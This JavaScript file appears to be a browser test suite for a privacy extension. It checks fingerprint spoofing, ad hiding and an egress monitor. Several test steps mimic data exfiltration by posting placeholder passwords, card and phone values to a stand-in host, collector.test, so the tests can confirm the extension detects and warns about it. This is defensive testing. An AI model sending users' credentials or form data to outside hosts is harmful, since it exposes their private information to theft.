// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 Vikentii Pachovskii and Browser Security contributors
import assert from 'node:assert/strict';
import {createServer} from 'node:http';
import {mkdir,mkdtemp,writeFile} from 'node:fs/promises';
import path from 'node:path';
process.env.PLAYWRIGHT_BROWSERS_PATH ||= path.resolve('node_modules/.cache/browsers');
const {chromium}=await import('playwright');
import {waitApplied,diagnostics,waitWidget,clickWidget,launchExtension} from './browser-helpers.mjs';
const root=process.argv.includes('--package') ? path.resolve('dist/browser-security'):process.cwd();
const server=createServer((req,res)=>{res.setHeader('Access-Control-Allow-Origin','*');res.setHeader('Access-Control-Allow-Headers','Content-Type');if(req.method === 'OPTIONS'){res.end();return;}res.setHeader('Content-Type','text/html');res.end(`<!doctype html><html><head><script>window.publicConfig=[];for(const name of ['__bs_config','__bs_stat','__bs_ready'])addEventListener(name,event=>publicConfig.push([name,event.detail]));window.portLeaks=[];addEventListener('message',event=>{if(event.data?.type === '__bs_port')portLeaks.push(event.data);});</script></head><body><h1>Audit fixture</h1><div class="audit-ad">Ad</div><iframe name="sink" hidden></iframe></body></html>`);});
await new Promise(resolve=>server.listen(0,'127.0.0.1',resolve));
const port=server.address().port,base=`http://audit.test:${port}`,external=`http://collector.test:${port}`;
await mkdir('test-results',{recursive:true});const profile=await mkdtemp(path.resolve('test-results/audit-profile-'));
let context,passed=0;const errors=[];
const scenario=async(name,run)=>{await run();passed++;console.log(`PASS ${name}`);};
try {
  context=await launchExtension(chromium, profile,{channel:'chromium',headless:true,viewport:{width:1440,height:1000},args:[`--disable-extensions-except=${root}`,`--load-extension=${root}`,'--no-proxy-server','--host-resolver-rules=MAP *.test 127.0.0.1',`--unsafely-treat-insecure-origin-as-secure=${base}`, '--use-fake-device-for-media-stream','--use-fake-ui-for-media-stream']});
  context.on('page',page=>page.on('pageerror',error=>errors.push(error.message)));
  const service=context.serviceWorkers()[0] || await context.waitForEvent('serviceworker'),id=new URL(service.url()).host;
  const ui=await context.newPage();await ui.goto(`chrome-extension://${id}/ui/options.html`);
  const send=message=>ui.evaluate(async message=>{const result=await chrome.runtime.sendMessage(message);if(!result.ok)throw Error(result.error);return result;},message);
  const merge=patch=>send({type:'merge',patch});const state=()=>send({type:'state'});
  const site=await context.newPage();
  const nativePermissionReads=await site.evaluate(async()=>{let reads=0;await navigator.permissions.query({get name(){reads++;return 'camera';}});return reads;});
  await site.goto(base);await waitApplied(ui,site,'active',true);
  const native=await site.evaluate(()=>({agent:navigator.userAgent,uaName:Object.getOwnPropertyDescriptor(Navigator.prototype,'userAgent').get.name,uaLength:Object.getOwnPropertyDescriptor(Navigator.prototype,'userAgent').get.length,sheets:document.adoptedStyleSheets.length,voices:speechSynthesis.getVoices().length}));
  await scenario('private channel hides configuration, seeds, ports, helper globals and runtime statistics',async()=>{
    await merge({fingerprint:{enabled:true,groups:{navigator:true,languages:true},values:{cpu:7}},ads:{enabled:true,network:false,selectors:['.audit-ad']}});
    await waitApplied(ui,site,'settings.fingerprint.values.cpu',7);
    await site.waitForFunction(()=>getComputedStyle(document.querySelector('.audit-ad')).display === 'none');
    const result=await site.evaluate(()=>({events:publicConfig,ports:portLeaks,helpers:['BSChannel','BSFingerprint','BSBrowser','BSWorkerRuntime','BSWorkerLauncher','BSEgress'].filter(key=>key in window),markers:document.querySelectorAll('[data-browser-security]').length,sheets:document.adoptedStyleSheets.length,css:[...document.styleSheets].map(sheet=>{try{return [...sheet.cssRules].map(rule=>rule.cssText).join('');}catch{return '';}}).join('')}));
    assert.deepEqual(result.events,[]);assert.deepEqual(result.ports,[]);assert.deepEqual(result.helpers,[]);assert.equal(result.markers,0);assert.equal(result.sheets,native.sheets);assert.doesNotMatch(result.css,/audit-ad/);
  });
  await scenario('native method metadata, PermissionStatus and IDB request shapes remain compatible',async()=>{
    await merge({device:{enabled:true}});await waitApplied(ui,site,'settings.device.enabled',true);
    const shape=await site.evaluate(async()=>{const getter=Object.getOwnPropertyDescriptor(Navigator.prototype,'userAgent').get;const status=await navigator.permissions.query({name:'camera'});const request=indexedDB.open('audit-denied');const own=Object.getOwnPropertyNames(request);let errorCount=0;await new Promise(resolve=>{request.addEventListener('error',()=>{errorCount++;resolve();});});let invalid=false;try{getter.call({});}catch(error){invalid=error instanceof TypeError;}return {name:getter.name,length:getter.length,code:Function.prototype.toString.call(getter),ownToString:Object.hasOwn(getter,'toString'),permissionOwn:Object.getOwnPropertyNames(status),permission:status instanceof PermissionStatus,state:status.state,requestOwn:own,request:request instanceof IDBOpenDBRequest,done:request.readyState,error:request.error.name,errorCount,invalid};});
    assert.equal(shape.name,native.uaName);assert.equal(shape.length,native.uaLength);assert.match(shape.code,/\[native code\]/);assert.equal(shape.ownToString,false);assert.deepEqual(shape.permissionOwn,[]);assert.equal(shape.permission,true);assert.equal(shape.state,'denied');assert.deepEqual(shape.requestOwn,[]);assert.equal(shape.request,true);assert.equal(shape.done,'done');assert.equal(shape.error,'NotAllowedError');assert.equal(shape.errorCount,1);assert.equal(shape.invalid,true);
    assert.equal(await site.evaluate(async()=>{let reads=0;await navigator.permissions.query({get name(){reads++;return 'camera';}});return reads;}),nativePermissionReads);
    assert.deepEqual(await site.evaluate(async()=>Object.getOwnPropertyNames(await navigator.getBattery())),[]);
    await merge({device:{enabled:false}});await waitApplied(ui,site,'settings.device.enabled',false);
    assert.equal(await site.evaluate(()=>new Promise(resolve=>{const req=indexedDB.open('audit-native');req.onsuccess=()=>{req.result.close();resolve(req.readyState);};req.onerror=()=>resolve(req.error.name);})), 'done');
  });
  await scenario('screen, touch, media queries, connection, locale and fonts expose coherent selected values',async()=>{
    await merge({fingerprint:{groups:{screen:true,window:true,mediaQueries:true,connection:true,voices:true,fonts:true},values:{mobile:true,maxTouchPoints:5,width:390,height:844,availWidth:390,availHeight:844,innerWidth:390,innerHeight:760,colorDepth:24,effectiveType:'3g',rtt:150,downlink:2,language:'de-DE',languages:['de-DE','de'],fonts:['Arial']}}});
    await waitApplied(ui,site,'settings.fingerprint.values.mobile',true);
    const result=await site.evaluate(()=>{document.fonts.add(new FontFace('Arial','local("Arial")'));document.fonts.add(new FontFace('Blocked Family','local("Arial")'));return {orientation:screen.orientation.type,depth:screen.colorDepth,pixels:screen.pixelDepth,touch:navigator.maxTouchPoints,pointer:matchMedia('(pointer: coarse)').matches,hover:matchMedia('(hover: none)').matches,portrait:matchMedia('(orientation: portrait)').matches,mixed:matchMedia('(min-width: 300px) and (prefers-reduced-motion: no-preference)').matches,connection:navigator.connection.effectiveType,rtt:navigator.connection.rtt,downlink:navigator.connection.downlink,locale:new Intl.Collator().resolvedOptions().locale,voices:speechSynthesis.getVoices().length,fontFamilies:[...document.fonts].map(face=>face.family),fontSize:document.fonts.size,fallback:document.fonts.check('16px "Blocked Family"') === document.fonts.check('16px sans-serif')};});
    assert.equal(result.orientation,'portrait-primary');assert.equal(result.depth,24);assert.equal(result.pixels,24);assert.equal(result.touch,5);for(const key of ['pointer','hover','portrait','mixed','fallback'])assert.equal(result[key],true,key);assert.equal(result.connection,'3g');assert.equal(result.rtt,150);assert.equal(result.downlink,2);assert.equal(result.locale.split('-')[0],'de');assert.equal(result.voices,0);assert.deepEqual(result.fontFamilies,['Arial']);assert.equal(result.fontSize,1);
    await merge({fingerprint:{enabled:false},ads:{enabled:false}});await waitApplied(ui,site,'settings.fingerprint.enabled',false);
    await site.waitForFunction(()=>getComputedStyle(document.querySelector('.audit-ad')).display !== 'none');
    assert.equal(await site.evaluate(()=>navigator.userAgent),native.agent);
  });
  await scenario('opt-in offline audio noise changes rendered samples while preserving AudioBuffer mutation',async()=>{
    await merge({fingerprint:{enabled:true,groups:{audio:true}}});await waitApplied(ui,site,'settings.fingerprint.groups.audio',true);
    const result=await site.evaluate(async()=>{const render=async()=>{const context=new OfflineAudioContext(1,2048,44100),osc=context.createOscillator();osc.connect(context.destination);osc.start();return context.startRendering();};const a=await render(),b=await render(),samples=a.getChannelData(0);samples[10]=.25;return {mutable:a.getChannelData(0)[10] === .25,different:samples.slice(20).some((sample,i)=>sample !== b.getChannelData(0)[i+20])};});assert.equal(result.mutable,true);assert.equal(result.different,true);
    await merge({fingerprint:{enabled:false}});await waitApplied(ui,site,'settings.fingerprint.enabled',false);
  });
  const tabId=await ui.evaluate(async url=>(await chrome.tabs.query({})).find(tab=>tab.url === url).id,site.url());
  const records=async()=>(await send({type:'state',tabId})).tab.egress;
  const settled=()=>site.waitForTimeout(350);
  const post=destination=>site.evaluate(async destination=>{await fetch(destination,{method:'POST',body:'email=PRIVATE_VALUE&password=SECRET_VALUE'});},destination);
  await scenario('egress is off by default and first-party metadata causes no warning',async()=>{
    await post(base+'/off');await settled();assert.deepEqual(await records(),[]);
    await merge({egress:{enabled:true}});await waitApplied(ui,site,'settings.egress.enabled',true);
    await post(base+'/private?token=URL_SECRET');await settled();const list=await records();assert.equal(list.length,1);assert.equal(list[0].host,'audit.test');assert.deepEqual(list[0].fields,['email','password']);assert.equal(!!(await diagnostics(ui,site)).ui.warning,false);assert.doesNotMatch(JSON.stringify(list),/PRIVATE_VALUE|SECRET_VALUE|URL_SECRET|\/private/);
  });
  await scenario('fetch, XHR, beacon and form attempts appear in the report and cross-host sensitive fields warn',async()=>{
    await post(external+'/collect');
    await site.evaluate(async external=>{await new Promise(resolve=>{const xhr=new XMLHttpRequest();xhr.open('POST',external+'/xhr');xhr.onloadend=resolve;xhr.send('phone=PHONE_SECRET');});navigator.sendBeacon(external+'/beacon',new URLSearchParams({card:'CARD_SECRET'}));const form=document.createElement('form');form.method='POST';form.action=external+'/form';form.target='sink';const password=document.createElement('input');password.type='password';password.name='password';password.value='FORM_SECRET';form.append(password);document.body.append(form);form.requestSubmit();},external);
    await settled();const list=await records();for(const kind of ['fetch','xhr','beacon','form'])assert.ok(list.some(record=>record.host === 'collector.test' && record.kind === kind),kind);
    const warning=await waitWidget(ui,site,'warning');assert.match(warning.text,/collector.test/);await clickWidget(ui,site,'warning','mute');await waitWidget(ui,site,'warning',false);
    const stored=await ui.evaluate(async()=>JSON.stringify((await chrome.storage.session.get('egressReports')).egressReports));assert.doesNotMatch(stored,/PRIVATE_VALUE|SECRET_VALUE|PHONE_SECRET|CARD_SECRET|FORM_SECRET|URL_SECRET|\/collect/);
    await ui.goto(`chrome-extension://${id}/ui/options.html#egress`);await ui.locator('#egress-report').waitFor();await ui.getByText('collector.test',{exact:true}).first().waitFor();await ui.screenshot({path:'test-results/egress-report.png',fullPage:true});
    const popup=await context.newPage();await popup.setViewportSize({width:360,height:600});await popup.goto(`chrome-extension://${id}/ui/popup.html`);await site.bringToFront();await popup.reload();await popup.locator('.egress-preview').waitFor();assert.match(await popup.locator('.egress-preview').innerText(),/collector.test/);assert.equal(await popup.locator('.switch').count(),11);assert.equal(await popup.evaluate(()=>document.documentElement.scrollWidth<=innerWidth),true);await popup.screenshot({path:'test-results/egress-popup.png'});await popup.close();
  });
  await scenario('a regular cross-host form navigation retains its metadata and original source host',async()=>{
    const formSite=await context.newPage();await formSite.goto(base+'/normal-form');await waitApplied(ui,formSite,'settings.egress.enabled',true);
    const formTab=await ui.evaluate(async url=>(await chrome.tabs.query({})).find(tab=>tab.url === url).id,formSite.url());
    await formSite.evaluate(external=>{const form=document.createElement('form');form.method='POST';form.action=external+'/top-form';const password=document.createElement('input');password.type='password';password.name='password';password.value='NAVIGATION_SECRET';form.append(password);document.body.append(form);form.requestSubmit();},external);
    await formSite.waitForURL(external+'/top-form');
    await waitApplied(ui,formSite,'host','collector.test');await formSite.waitForTimeout(350);
    await ui.waitForFunction(async id=>(await chrome.runtime.sendMessage({type:'state',tabId:id})).tab.egress.some(record=>record.kind === 'form' && record.sourceHost === 'audit.test' && record.host === 'collector.test'),formTab,{timeout:10000});
    assert.doesNotMatch(JSON.stringify((await send({type:'state',tabId:formTab})).tab.egress),/NAVIGATION_SECRET|top-form/);
    assert.equal(!!(await diagnostics(ui,formSite)).ui.warning,false,'Previous source must not warn on the destination page');
    await formSite.close();await ui.waitForFunction(async id=>!(await chrome.storage.session.get('egressReports')).egressReports[id],formTab);
  });
  await scenario('pause, exclusion, trusted hosts, fast blocking and tab closure respect egress policy',async()=>{
    await send({type:'clearEgress'});await send({type:'pause',tabId,value:true});await waitApplied(ui,site,'active',false);await post(external+'/paused');await settled();assert.deepEqual(await records(),[]);
    await send({type:'pause',tabId,value:false});await merge({excluded:['audit.test']});await waitApplied(ui,site,'active',false);await post(external+'/excluded');await settled();assert.deepEqual(await records(),[]);
    await merge({excluded:[],egress:{trusted:['collector.test']}});await waitApplied(ui,site,'active',true);await post(external+'/trusted');await settled();assert.equal((await records()).length,1);assert.equal(!!(await diagnostics(ui,site)).ui.warning,false);
    await send({type:'blockEgress',host:'collector.test'});assert.equal(await site.evaluate(async url=>{try{await fetch(url);return false;}catch{return true;}},external+'/blocked'),true);
    const idToClose=tabId;await site.close();await ui.waitForFunction(async tabId=>!(await chrome.storage.session.get('egressReports')).egressReports[tabId],idToClose);
    assert.deepEqual((await state()).egress,[]);
  });
  assert.deepEqual(errors,[]);await writeFile('test-results/audit-browser-report.json',JSON.stringify({passed,errors,browser:context.browser().version()},null,2));console.log(`${passed} audit browser scenarios passed`);
} catch(error) {await writeFile('test-results/audit-browser-failure.txt',String(error.stack)+'\n'+JSON.stringify(errors));throw error;}
finally {await context?.close();await new Promise(resolve=>server.close(resolve));}
